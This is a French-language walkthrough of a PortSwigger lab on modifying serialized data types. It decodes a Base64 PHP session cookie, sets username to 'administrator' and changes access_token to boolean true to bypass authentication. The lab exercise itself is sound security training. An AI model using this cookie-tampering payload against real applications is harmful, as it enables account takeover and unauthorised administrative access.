---
icon: box-open
---

# Modification des types de données sérialisées

### Modifying serialized data types

{% embed url="https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-data-types" %}

**Objectif du laboratoire**

Ce laboratoire utilise un mécanisme de session basé sur la sérialisation et présente une vulnérabilité permettant de contourner l’authentification.\
Le but est de modifier l’objet sérialisé contenu dans le cookie de session afin d’accéder au compte **administrateur**, puis de supprimer l’utilisateur **carlos**.

**Accès initial**

On peut se connecter avec les identifiants suivants :

* **Utilisateur** : `wiener`
* **Mot de passe** : `peter`

Après la connexion, le serveur renvoie un cookie de session contenant un objet sérialisé et encodé en Base64.

**Cookie de session obtenu**

Le cookie de session a la valeur suivante :

{% code overflow="wrap" %}
```bash
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJybWNjYzI1MzQwcnMyMXF4bnptd2c0ZGd6c2FsZGo1dyI7fQ%3d%3d
```
{% endcode %}

**Décodage Base64**

Après décodage, on obtient l’objet PHP sérialisé suivant :

{% code overflow="wrap" %}
```json
O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"rmccc25340rs21qxnzmwg4dgzsaldj5w";}%3d%3d
```
{% endcode %}

Cet objet représente une instance de la classe `User` avec deux propriétés :

* `username`
* `access_token`

**Analyse du comportement**

* Si un caractère du `access_token` est modifié, le serveur renvoie une erreur, ce qui indique que ce champ est normalement validé.
* Le champ `username` est utilisé pour déterminer le rôle de l’utilisateur.

<figure><img src="../../.gitbook/assets/{7358AF57-3D07-416F-A880-A933259662B2}.png" alt=""><figcaption></figcaption></figure>

**Exploitation de la vulnérabilité**

**Modification du nom d’utilisateur**\
On remplace la valeur de `username` par `administrator` en ajustant correctement la longueur de la chaîne (`s:13`).

{% code overflow="wrap" %}
```json
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";s:32:"rmccc25340rs21qxnzmwg4dgzsaldj5w";}%3d%3d
```
{% endcode %}

**Changement du type de donnée du token**\
Au lieu de fournir un `access_token` de type chaîne (`string`), on modifie son type en booléen (`b:1`, équivalent à `true`).

Objet sérialisé final :

{% code overflow="wrap" %}
```json
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";b:1;}%3d%3d
```
{% endcode %}

Après ré-encodage en Base64 et insertion dans le cookie de session, le serveur accepte l’objet sans vérifier correctement le type du token.

L’application considère alors la session comme valide pour l’utilisateur **administrator**.

<figure><img src="../../.gitbook/assets/{3BDF9086-E532-42FC-AE75-6E1FB6A1F6CA}.png" alt=""><figcaption></figcaption></figure>
